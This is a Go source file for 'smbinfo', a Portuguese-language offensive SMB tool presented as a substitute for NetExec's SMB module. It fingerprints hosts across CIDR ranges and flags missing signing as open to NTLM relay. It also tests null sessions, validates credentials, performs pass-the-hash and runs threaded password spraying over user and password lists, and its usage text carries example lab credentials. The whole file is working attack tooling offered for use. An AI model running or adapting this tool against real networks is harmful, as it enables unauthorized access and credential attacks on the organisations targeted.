package main

import (
	"context"
	"encoding/hex"
	"fmt"
	"net"
	"os"
	"os/signal"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"
)

const version = "1.0"

type options struct {
	targets  []string
	user     string
	pass     string
	ntHash   string
	domain   string
	timeout  time.Duration
	threads  int
	quiet    bool
	userFile string
	passFile string
}

func usage() {
	fmt.Fprintf(os.Stderr, `smbinfo %s — fingerprint SMB e checagem de credencial/hash (substituto de nxc smb)

USO
  smbinfo <alvo> [alvo...] [opções]           # fingerprint (nome/domínio/OS/signing/null-auth)
  smbinfo <alvo> -u <user> -p <senha> [-d dom]
  smbinfo <alvo> -u <user> -H <nthash> [-d dom]   # pass-the-hash

ALVO
  IP, host ou CIDR (172.20.2.0/24). Porta 445 assumida (use ip:porta p/ outra).

AUTENTICAÇÃO (sem nenhuma → só fingerprint + teste de null session)
  -u <user>        usuário            | -U <arquivo>  lista de usuários
  -p <senha>       senha              | -P <arquivo>  lista de senhas (spray)
  -H <nthash>      NT hash (32 hex) para pass-the-hash
  -d, -domain <d>  domínio            (padrão: o domínio anunciado pelo alvo)

OPÇÕES
  -t <n>           alvos/tentativas simultâneos                 (padrão: 20)
  -timeout <s>     timeout por conexão                          (padrão: 5)
  -q               só as linhas de resultado
  -json            stdout em NDJSON (um evento por linha) em vez do texto;
                   o progresso continua no stderr. Ver programas/EVENTOS.md
  -h, --help       esta ajuda

EXEMPLOS
  # fingerprint + null auth, como "nxc smb 172.20.15.122"
  smbinfo 172.20.15.122

  # varredura de fingerprint numa faixa
  smbinfo 172.20.2.0/24 -t 40

  # validar credencial (o "(Pwn3d!)")
  smbinfo 172.20.15.122 -u svc_mgmt -p 'St1ngOps_Svc24' -d alvo-d.lab

  # pass-the-hash
  smbinfo 172.20.2.67 -u administrator -H <nthash> -d corp-a.lab

  # spray de uma senha em vários usuários
  smbinfo 172.20.2.67 -U users.txt -p 'Summer2026!' -d corp-a.lab

  # alimentar o motor: um evento JSON por linha
  smbinfo 172.20.15.122 -json | jq -c .
`, version)
}

func die(format string, a ...any) {
	fmt.Fprintf(os.Stderr, "smbinfo: "+format+"\n", a...)
	fmt.Fprintln(os.Stderr, `tente "smbinfo -h"`)
	emitEnd(false, fmt.Sprintf(format, a...))
	os.Exit(2)
}

func parseArgs(argv []string) *options {
	o := &options{timeout: 5 * time.Second, threads: 20}
	next := func(i *int, name string) string {
		if *i+1 >= len(argv) {
			die("a opção %s exige um valor", name)
		}
		*i++
		return argv[*i]
	}
	for i := 0; i < len(argv); i++ {
		a := argv[i]
		switch a {
		case "-h", "--help":
			usage()
			os.Exit(0)
		case "-u", "-user":
			o.user = next(&i, a)
		case "-U":
			o.userFile = next(&i, a)
		case "-p", "-pass":
			o.pass = next(&i, a)
		case "-P":
			o.passFile = next(&i, a)
		case "-H", "-hash":
			o.ntHash = strings.TrimSpace(next(&i, a))
		case "-d", "-domain":
			o.domain = next(&i, a)
		case "-t":
			o.threads, _ = strconv.Atoi(next(&i, a))
		case "-timeout":
			v, _ := strconv.Atoi(next(&i, a))
			o.timeout = time.Duration(v) * time.Second
		case "-q":
			o.quiet = true
		case "-json", "--json":
			jsonOut = true
		case "--shares", "--rid-brute", "--users", "--pass-pol":
			fmt.Fprintf(os.Stderr, "[!] %s exige DCE/RPC (srvsvc/samr) e está fora do escopo do smbinfo — use nxc/impacket para isso\n", a)
		default:
			if strings.HasPrefix(a, "-") {
				die("opção desconhecida: %s", a)
			}
			o.targets = append(o.targets, a)
		}
	}
	if len(o.targets) == 0 {
		usage()
		fmt.Fprintln(os.Stderr, "\nsmbinfo: informe ao menos um alvo")
		os.Exit(2)
	}
	if o.threads < 1 {
		o.threads = 1
	}
	return o
}

func main() {
	o := parseArgs(os.Args[1:])
	emitBegin(os.Args[1:])
	ctx, cancel := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer cancel()

	hosts := expandTargets(o.targets)

	var nt []byte
	if o.ntHash != "" {
		var err error
		nt, err = hex.DecodeString(o.ntHash)
		if err != nil || len(nt) != 16 {
			die("NT hash inválido (32 hex): %v", err)
		}
	}

	users := listOrSingle(o.userFile, o.user)
	passwords := listOrSingle(o.passFile, o.pass)

	jobs := make(chan string, o.threads)
	var wg sync.WaitGroup
	for i := 0; i < o.threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for host := range jobs {
				if ctx.Err() != nil {
					return
				}
				handleHost(ctx, o, host, nt, users, passwords)
			}
		}()
	}
	for _, h := range hosts {
		select {
		case jobs <- h:
		case <-ctx.Done():
		}
		if ctx.Err() != nil {
			break
		}
	}
	close(jobs)
	wg.Wait()

	if ctx.Err() != nil {
		emitEnd(false, "interrompido por sinal")
	} else {
		emitEnd(true, "")
	}
}

func handleHost(ctx context.Context, o *options, host string, nt []byte, users, passwords []string) {
	conn, err := dialSMB(ctx, host, o.timeout)
	if err != nil {
		if !jsonOut && !o.quiet {
			fmt.Printf("SMB  %-21s  [conexão falhou: %v]\n", host, err)
		}
		noteHostErr(host, "conexão", err)
		return
	}
	defer conn.c.Close()
	if err := conn.negotiate(ctx); err != nil {
		if !jsonOut {
			fmt.Printf("SMB  %-21s  [negotiate falhou: %v]\n", host, err)
		}
		noteHostErr(host, "negotiate", err)
		return
	}
	ch, _, err := conn.sessionSetup(nil, "", "")
	if err != nil || ch == nil {
		if !jsonOut {
			fmt.Printf("SMB  %-21s  %-10s  [sem fingerprint: %v]\n", host, dialectName(conn.dialect), err)
		}
		noteHostErr(host, "fingerprint", err)
		return
	}
	if !jsonOut {
		signing := "signing:not-required (NTLM RELAY VIÁVEL)"
		if conn.signing {
			signing = "signing:required"
		}
		osStr := "Windows (versão n/d)"
		if ch.osVersion != "" {
			osStr = "Windows " + osFriendly(ch.osVersion)
		}
		fmt.Printf("SMB  %-21s  %-9s  %s (name:%s) (domain:%s) (%s)\n",
			host, dialectName(conn.dialect), osStr, ch.netbiosComputer, ch.dnsDomain, signing)
	}
	emitHost(host, conn.signing, ch)

	domain := o.domain
	if domain == "" {
		domain = ch.dnsDomain
		if domain == "" {
			domain = ch.netbiosDomain
		}
	}

	if len(users) == 0 {
		testNull(ctx, o, host)
		return
	}
	for _, u := range users {
		if nt != nil {
			checkAuth(ctx, o, host, u, "", nt, domain, "hash")
			continue
		}
		for _, p := range passwords {
			if checkAuth(ctx, o, host, u, p, ntlmOf(p), domain, "senha") {
				break
			}
		}
	}
}

func testNull(ctx context.Context, o *options, host string) {
	conn, err := dialSMB(ctx, host, o.timeout)
	if err != nil {
		noteHostErr(host, "null auth (conexão)", err)
		return
	}
	defer conn.c.Close()
	if err := conn.negotiate(ctx); err != nil {
		noteHostErr(host, "null auth (negotiate)", err)
		return
	}
	empty := ntlmOf("")
	_, st, err := conn.sessionSetup(empty, "", "")
	label := "Null Auth: False"
	nullOK := err == nil && st == statusSuccess
	if nullOK {
		label = "Null Auth: True"
	}
	if !jsonOut {
		fmt.Printf("SMB  %-21s  [%s]\n", host, label)
	}
	if nullOK {
		emitNullAuth(host)
	}
}

func checkAuth(ctx context.Context, o *options, host, user, pass string, nt []byte, domain, kind string) bool {
	conn, err := dialSMB(ctx, host, o.timeout)
	if err != nil {
		noteHostErr(host, "auth (conexão)", err)
		return false
	}
	defer conn.c.Close()
	if err := conn.negotiate(ctx); err != nil {
		noteHostErr(host, "auth (negotiate)", err)
		return false
	}
	_, st, err := conn.sessionSetup(nt, user, domain)
	cred := user + ":" + pass
	secret := pass
	if kind == "hash" {
		cred = user + ":" + o.ntHash
		secret = o.ntHash
	}
	switch {
	case err == nil && st == statusSuccess:
		if !jsonOut {
			fmt.Printf("SMB  %-21s  [+] %s\\%s  (Pwn3d!)\n", host, domain, cred)
		}
		emitCred(host, user, secret, kind, domain, true, false)
		return true
	case st == statusPasswordExpired:
		if !jsonOut {
			fmt.Printf("SMB  %-21s  [+] %s\\%s  (senha correta, EXPIRADA)\n", host, domain, cred)
		}
		emitCred(host, user, secret, kind, domain, false, true)
		return true
	case st == statusAccountDisabled || st == statusAccountLocked:
		if !jsonOut {
			fmt.Printf("SMB  %-21s  [-] %s\\%s  (%s)\n", host, domain, cred, statusName(st))
		}
		return false
	case st == statusLogonFailure:
		if !jsonOut && !o.quiet {
			fmt.Printf("SMB  %-21s  [-] %s\\%s  (logon falhou)\n", host, domain, cred)
		}
		return false
	default:
		if !jsonOut && !o.quiet {
			fmt.Printf("SMB  %-21s  [-] %s\\%s  (%s)\n", host, domain, cred, statusName(st))
		}
		return false
	}
}

func ntlmOf(pw string) []byte { h := ntlmBytes(pw); return h[:] }

func osFriendly(v string) string {
	builds := map[string]string{
		"17763": "Server 2019 (17763)", "20348": "Server 2022 (20348)",
		"14393": "Server 2016 (14393)", "9600": "Server 2012 R2 (9600)",
		"22000": "11 (22000)", "19041": "10 (19041)", "7601": "7/2008R2 (7601)",
	}
	for b, name := range builds {
		if strings.Contains(v, b) {
			return name + " [" + v + "]"
		}
	}
	return v
}

func listOrSingle(file, single string) []string {
	if file != "" {
		return loadLines(file)
	}
	if single != "" {
		return []string{single}
	}
	return nil
}

func loadLines(path string) []string {
	data, err := os.ReadFile(path)
	if err != nil {
		die("%v", err)
	}
	var out []string
	for _, l := range strings.Split(string(data), "\n") {
		if l = strings.TrimSpace(l); l != "" && !strings.HasPrefix(l, "#") {
			out = append(out, l)
		}
	}
	return out
}

func expandTargets(specs []string) []string {
	var out []string
	seen := map[string]bool{}
	add := func(h string) {
		if h != "" && !seen[h] {
			seen[h] = true
			out = append(out, h)
		}
	}
	for _, s := range specs {
		if !strings.Contains(s, "/") {
			add(s)
			continue
		}
		ip, ipnet, err := net.ParseCIDR(s)
		if err != nil {
			die("CIDR inválido %q: %v", s, err)
		}
		for cur := ip.Mask(ipnet.Mask).To4(); cur != nil && ipnet.Contains(cur); cur = nextIP(cur) {
			add(cur.String())
		}
	}
	return out
}

func nextIP(ip net.IP) net.IP {
	out := make(net.IP, len(ip))
	copy(out, ip)
	for i := len(out) - 1; i >= 0; i-- {
		out[i]++
		if out[i] != 0 {
			break
		}
	}
	return out
}
